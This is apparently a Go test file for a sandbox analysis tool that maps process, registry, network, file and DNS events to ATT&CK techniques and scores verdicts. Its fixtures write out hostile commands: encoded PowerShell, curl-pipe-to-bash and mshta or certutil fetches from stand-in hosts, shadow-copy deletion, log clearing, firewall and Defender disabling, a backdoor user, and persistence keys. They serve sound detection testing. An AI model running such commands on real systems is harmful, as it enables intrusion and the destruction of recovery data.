package analysis

import (
	"encoding/json"
	"strings"
	"testing"

	"github.com/anubhavg-icpl/cherry/internal/session"
)

func ids(tags []Tag) string {
	var s []string
	for _, t := range tags {
		s = append(s, t.ID)
	}
	return strings.Join(s, ",")
}

func objOf(t *testing.T, js string) obj {
	t.Helper()
	o, ok := parseObj(json.RawMessage(js))
	if !ok {
		t.Fatalf("bad fixture %s", js)
	}
	return o
}

// Each rule fires on the behaviour it names, and the benign look-alikes an
// analyst sees in every run do NOT fire (a tag on normal activity would make
// every verdict "suspicious" and teach analysts to ignore it).
func TestAttackRulesTagTheBehaviourAndNotLookAlikes(t *testing.T) {
	cmd := func(c string) string { b, _ := json.Marshal(map[string]string{"CommandLine": c}); return string(b) }
	cases := []struct {
		name, kind, data, want string
	}{
		{"encoded powershell", "proc", cmd(`powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA`), "T1059.001,T1027"},
		{"plain powershell", "proc", cmd(`"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -File x.ps1`), "T1059.001"},
		{"cmd /c", "proc", cmd(`C:\Windows\system32\cmd.exe /c echo hi`), "T1059.003"},
		{"sh -c", "proc", cmd(`/bin/sh -c id`), "T1059.004"},
		{"wscript", "proc", cmd(`wscript.exe C:\Users\a\Desktop\temp\inv.vbs`), "T1059.005"},
		{"mshta", "proc", cmd(`mshta.exe http://203.0.113.7/a.hta`), "T1218.005"},
		{"regsvr32 squiblydoo", "proc", cmd(`regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll`), "T1218.010"},
		{"rundll32", "proc", cmd(`rundll32.exe C:\x.dll,Start`), "T1218.011"},
		{"rundll32 of a user-dir dll", "proc", cmd(`"C:\Windows\system32\rundll32.exe" C:\Users\a\AppData\Roaming\x.dll,DllMain`), "T1218.011"},
		{"rundll32 javascript", "proc", cmd(`rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";alert(1)`), "T1218.011"},
		{"rundll32 url.dll to a URL", "proc", cmd(`rundll32.exe url.dll,FileProtocolHandler http://203.0.113.7/a.hta`), "T1218.011"},
		{"windows' own pca task", "proc", cmd(`"C:\Windows\system32\rundll32.exe" C:\Windows\system32\PcaSvc.dll,PcaPatchSdbTask`), ""},
		{"windows dll by bare name", "proc", cmd(`rundll32.exe shell32.dll,Control_RunDLL`), ""},
		{"certutil download", "proc", cmd(`certutil -urlcache -split -f http://x/a.exe a.exe`), "T1140"},
		{"base64 decode", "proc", cmd(`sh -c echo aGk= | base64 -d`), "T1059.004,T1140"},
		{"schtasks create", "proc", cmd(`schtasks /create /tn upd /tr C:\x.exe /sc minute`), "T1053.005"},
		{"crontab", "proc", cmd(`crontab /tmp/c`), "T1053.003"},
		{"shadow copies", "proc", cmd(`vssadmin.exe Delete Shadows /All /Quiet`), "T1490"},
		{"bcdedit", "proc", cmd(`bcdedit /set {default} recoveryenabled No`), "T1490"},
		{"clear event log", "proc", cmd(`wevtutil.exe cl Security`), "T1685.005"},
		{"clear history", "proc", cmd(`bash -c history -c`), "T1059.004,T1070.003"},
		{"firewall off", "proc", cmd(`netsh advfirewall set allprofiles state off`), "T1686"},
		{"iptables flush", "proc", cmd(`iptables -F`), "T1686"},
		{"new local user", "proc", cmd(`net user backdoor P@ss /add`), "T1136.001"},
		{"useradd", "proc", cmd(`useradd -m sysd`), "T1136.001"},
		{"systeminfo", "proc", cmd(`systeminfo`), "T1082"},
		{"whoami", "proc", cmd(`whoami /all`), "T1033"},
		{"curl pipe sh", "proc", cmd(`curl -s http://x/i.sh | bash`), "T1105"},
		{"no command line uses name", "proc", `{"ProcessName":"mshta"}`, "T1218.005"},
		// look-alikes that must stay clean
		{"browser", "proc", cmd(`"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer`), ""},
		{"powershell in a path word", "proc", cmd(`C:\tools\powershellish\app.exe`), ""},
		{"short -e flag", "proc", cmd(`powershell -e x`), "T1059.001"},
		{"bash script, no -c", "proc", cmd(`/usr/bin/bash /home/a/build.sh`), ""},
		{"cron's own sysstat job", "proc", `{"CommandLine":"/bin/sh -c command -v debian-sa1 > /dev/null && debian-sa1 1 1","ParentProcessName":"cron"}`, ""},
		{"acpid power button", "proc", `{"CommandLine":"/bin/sh -c /etc/acpi/actions/hibinit-power.sh","ParentProcessName":"acpid"}`, ""},
		{"sample's own sh -c", "proc", `{"CommandLine":"/bin/sh -c id","ParentProcessName":"mirai"}`, "T1059.004"},
		{"curl without pipe", "proc", cmd(`curl -O http://x/readme.txt`), ""},
		// lab runs (attack.go cites the samples)
		{"defender exclusion of the sample", "proc", cmd(`"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" Add-MpPreference -ExclusionPath "C:\Users\a\Desktop\temp\x.exe"`), "T1059.001,T1685"},
		{"defender realtime off", "proc", cmd(`powershell Set-MpPreference -DisableRealtimeMonitoring $true`), "T1059.001,T1685"},
		{"defender exclusion removed", "proc", cmd(`powershell Remove-MpPreference -ExclusionPath C:\build`), "T1059.001"},
		{"defender tuned, not weakened", "proc", cmd(`powershell Set-MpPreference -SignatureUpdateInterval 1`), "T1059.001"},
		{"sample re-starts itself bare", "proc", `{"ProcessName":"asyncrat","ParentProcessName":"asyncrat","ParentProcessId":5472,"CommandLine":"\"C:\\Users\\a\\Desktop\\temp\\asyncrat.exe\" "}`, "T1055.012"},
		{"edge setup re-starts itself", "proc", `{"ProcessName":"setup","ParentProcessName":"setup","CommandLine":"\"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\157.0\\Installer\\setup.exe\""}`, ""},
		{"electron child of the same name", "proc", `{"ProcessName":"Code","ParentProcessName":"Code","CommandLine":"\"C:\\Users\\a\\AppData\\Local\\Programs\\VS Code\\Code.exe\" --type=renderer"}`, ""},
		{"same name, no command line reported", "proc", `{"ProcessName":"x","ParentProcessName":"x","Path":"C:\\Users\\a\\x.exe"}`, ""},
		{"sample started by explorer", "proc", `{"ProcessName":"x","ParentProcessName":"explorer","CommandLine":"\"C:\\Users\\a\\Desktop\\temp\\x.exe\" "}`, ""},

		{"run key", "reg", `{"PSPath":"HKEY_USERS\\S-1-5-21-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run","Name":"upd","Value":"C:\\x.exe"}`, "T1547.001"},
		{"runonce", "reg", `{"PSPath":"HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce","Name":"a","Value":"b"}`, "T1547.001"},
		{"service", "reg", `{"PSPath":"HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\evilsvc","Name":"ImagePath","Value":"C:\\x.exe"}`, "T1543.003"},
		{"winlogon", "reg", `{"PSPath":"HKEY_USERS\\S-1-5-21-1\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon","Name":"Shell","Value":"explorer.exe,x.exe"}`, "T1547.004"},
		{"appinit", "reg", `{"PSPath":"HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows","Name":"AppInit_DLLs","Value":"x.dll"}`, "T1546.010"},
		{"other value under Windows key", "reg", `{"PSPath":"HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows","Name":"Spooler","Value":"yes"}`, ""},
		{"cron.d", "reg", `{"PSPath":"/etc/cron.d/","Name":"upd","Value":"* * * * * root x"}`, "T1053.003"},
		{"user crontab", "reg", `{"PSPath":"/var/spool/cron/crontabs/","Name":"root","Value":"x"}`, "T1053.003"},
		{"systemd unit", "reg", `{"PSPath":"/etc/systemd/system/","Name":"x.service","Value":"[Service]"}`, "T1543.002"},
		{"user systemd", "reg", `{"PSPath":"/home/a/.config/systemd/user/","Name":"x.service","Value":"y"}`, "T1543.002"},
		{"bashrc", "reg", `{"PSPath":"/home/a/","Name":".bashrc","Value":"x"}`, "T1546.004"},
		{"profile.d", "reg", `{"PSPath":"/etc/profile.d/","Name":"x.sh","Value":"x"}`, "T1546.004"},
		{"xdg autostart", "reg", `{"PSPath":"/home/a/.config/autostart/","Name":"x.desktop","Value":"x"}`, "T1547.013"},
		{"ld.so.preload", "reg", `{"PSPath":"/etc/","Name":"ld.so.preload","Value":"/tmp/x.so"}`, "T1574.006"},
		{"authorized_keys", "reg", `{"PSPath":"/root/.ssh/","Name":"authorized_keys","Value":"ssh-ed25519 AAAA"}`, "T1098.004"},
		{"sudoers.d", "reg", `{"PSPath":"/etc/sudoers.d/","Name":"x","Value":"ALL"}`, "T1548.003"},
		{"udev", "reg", `{"PSPath":"/etc/udev/rules.d/","Name":"99-x.rules","Value":"RUN+="}`, "T1546.017"},
		{"apt hook", "reg", `{"PSPath":"/etc/apt/apt.conf.d/","Name":"99x","Value":"APT::Update::Pre-Invoke"}`, "T1546.016"},
		{"rc.local", "reg", `{"PSPath":"/etc/","Name":"rc.local","Value":"x"}`, "T1037.004"},

		{"odd port", "net", `{"RemoteAddress":"203.0.113.7","RemotePort":4444}`, "T1571"},
		{"https", "net", `{"RemoteAddress":"203.0.113.7","RemotePort":443}`, ""},
		{"exe download", "httpdump", `{"Url":"http://203.0.113.7/payload.exe","Method":"GET"}`, "T1105"},
		{"script with query", "httpdump", `{"Url":"http://x/a.ps1?v=2"}`, "T1105"},
		{"web page", "httpdump", `{"Url":"https://example.com/index.html"}`, ""},
		{"exe in a path segment only", "httpdump", `{"Url":"https://x/setup.exe/readme"}`, ""},
		{"vidar steam dead drop", "httpdump", `{"Url":"https://steamcommunity.com/profiles/76561198595137506/gate","Method":"POST","Headers":{"User-Agent":"Mozilla/5.0"}}`, "T1102.001"},
		{"vidar telegram dead drop", "httpdump", `{"Url":"https://telegram.me/n13zdne/gate","Method":"POST","Headers":{"User-Agent":"Mozilla/5.0"}}`, "T1102.001"},
		{"steam store page", "httpdump", `{"Url":"https://store.steampowered.com/app/570","Method":"GET","Headers":{"User-Agent":"Mozilla/5.0"}}`, ""},
		{"telegram home", "httpdump", `{"Url":"https://telegram.org/","Method":"GET","Headers":{"User-Agent":"Mozilla/5.0"}}`, ""},
		{"request without user-agent", "httpdump", `{"Url":"http://c2.example.test/","Method":"GET","Headers":{"Connection":"Keep-Alive","Host":"c2.example.test"}}`, "T1071.001"},
		{"browser request", "httpdump", `{"Url":"http://www.msftconnecttest.com/redirect","Method":"GET","Headers":{"Host":"www.msftconnecttest.com","user-agent":"Mozilla/5.0"}}`, ""},
		{"empty headers", "httpdump", `{"Url":"http://x/","Headers":{}}`, ""},
		{"startup folder file", "file", `{"Action":"created","Path":"C:\\Users\\a\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk"}`, "T1547.001"},
		{"task file", "file", `{"Action":"created","Path":"C:\\Windows\\System32\\Tasks\\upd"}`, "T1053.005"},
		{"linux unit file", "file", `{"Action":"modified","Path":"/etc/systemd/system/x.service"}`, "T1543.002"},
		{"deleted startup file", "file", `{"Action":"deleted","Path":"C:\\Users\\a\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk"}`, ""},
		{"ordinary drop", "file", `{"Action":"created","Path":"C:\\Users\\a\\AppData\\Local\\Temp\\x.tmp"}`, ""},
		{"txt lookup", "dns", `{"Name":"cmd.evil.test","Type":"TXT"}`, "T1071.004"},
		{"tunnel label", "dns", `{"Name":"` + strings.Repeat("a", 45) + `.evil.test","Type":"A"}`, "T1071.004"},
		{"normal lookup", "dns", `{"Name":"www.example.com","Type":"A"}`, ""},
	}
	for _, c := range cases {
		tags := tagsFor(c.kind, objOf(t, c.data))
		if got := ids(tags); got != c.want {
			t.Errorf("%s: tags %q, want %q", c.name, got, c.want)
		}
		for _, tg := range tags {
			if tg.Name == "" || tg.Why == "" {
				t.Errorf("%s: tag %+v lacks a name or evidence", c.name, tg)
			}
		}
	}
}

// Verdict levels follow the score thresholds; a technique counts once no
// matter how many cards show it; reasons list the heaviest first.
func TestVerdictScoresDistinctTechniquesHeaviestFirst(t *testing.T) {
	card := func(tags ...Tag) Card { return Card{Tags: tags} }
	if v := verdictOf(); v.Level != "none" || v.Score != 0 || v.Reasons == nil {
		t.Fatalf("empty: %+v", v)
	}
	ps := tPowerShell.tag("a")
	if v := verdictOf([]Card{card(ps), card(ps), card(ps)}); v.Level != "none" || v.Score != 1 {
		t.Fatalf("one light technique repeated: %+v", v)
	}
	if v := verdictOf([]Card{card(ps)}, []Card{card(tNonStdPort.tag("b"))}); v.Level != "suspicious" || v.Score != 3 {
		t.Fatalf("suspicious: %+v", v)
	}
	v := verdictOf([]Card{card(ps)}, []Card{card(tRunKey.tag("Run = x.exe"))}, []Card{card(tInhibit.tag("vssadmin"))})
	if v.Level != "malicious" || v.Score != 9 || len(v.Reasons) != 3 ||
		!strings.HasPrefix(v.Reasons[0], "T1490 Inhibit System Recovery: vssadmin") || !strings.HasPrefix(v.Reasons[2], "T1059.001") {
		t.Fatalf("malicious: %+v", v)
	}
}

// End to end through Build: a dropper session gets tagged cards and a
// malicious verdict with its reasons; the replay cut-off before the
// persistence step lowers it, so the verdict follows the slider.
func TestBuildTagsCardsAndVerdictFollowsReplay(t *testing.T) {
	evs := []session.Event{
		ev(1000, "proc", `{"ProcessName":"powershell","Id":7,"CommandLine":"powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A"}`),
		ev(5000, "reg", `{"PSPath":"HKEY_USERS\\S-1-5-21-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run","Name":"upd","Value":"C:\\x.exe"}`),
	}
	full := enricher(t).Build(evs, 0)
	if ids(full.Proc[0].Tags) != "T1059.001,T1027" || ids(full.Reg[0].Tags) != "T1547.001" {
		t.Fatalf("tags: %+v %+v", full.Proc[0].Tags, full.Reg[0].Tags)
	}
	if full.Verdict.Level != "malicious" || full.Verdict.Score != 7 {
		t.Fatalf("full verdict: %+v", full.Verdict)
	}
	early := enricher(t).Build(evs, 2000)
	if early.Verdict.Level != "suspicious" || early.Verdict.Score != 4 {
		t.Fatalf("verdict before the Run key: %+v", early.Verdict)
	}
	b, _ := json.Marshal(enricher(t).Build([]session.Event{ev(1, "net", `{"RemoteAddress":"8.8.8.8","RemotePort":443}`)}, 0))
	if !strings.Contains(string(b), `"tags":[]`) || !strings.Contains(string(b), `"reasons":[]`) {
		t.Fatalf("tags/reasons must be [] not null for the UI: %s", b)
	}
}

// Vidar's dead-drop POSTs alone make a run malicious; a person merely
// opening a Steam profile stays suspicious.
func TestDeadDropPostIsMaliciousButAProfileVisitIsNot(t *testing.T) {
	card := func(method, url string) Card {
		o, _ := parseObj(json.RawMessage(`{"Url":"` + url + `","Method":"` + method + `","Headers":{"User-Agent":"Mozilla/5.0"}}`))
		return Card{Tags: tagsFor("httpdump", o)}
	}
	post := verdictOf([]Card{card("POST", "https://steamcommunity.com/profiles/76561198595137506/gate")})
	get := verdictOf([]Card{card("GET", "https://steamcommunity.com/id/gaben")})
	if post.Level != "malicious" || get.Level != "suspicious" {
		t.Fatalf("POST %s %d, GET %s %d: want malicious, suspicious", post.Level, post.Score, get.Level, get.Score)
	}
}
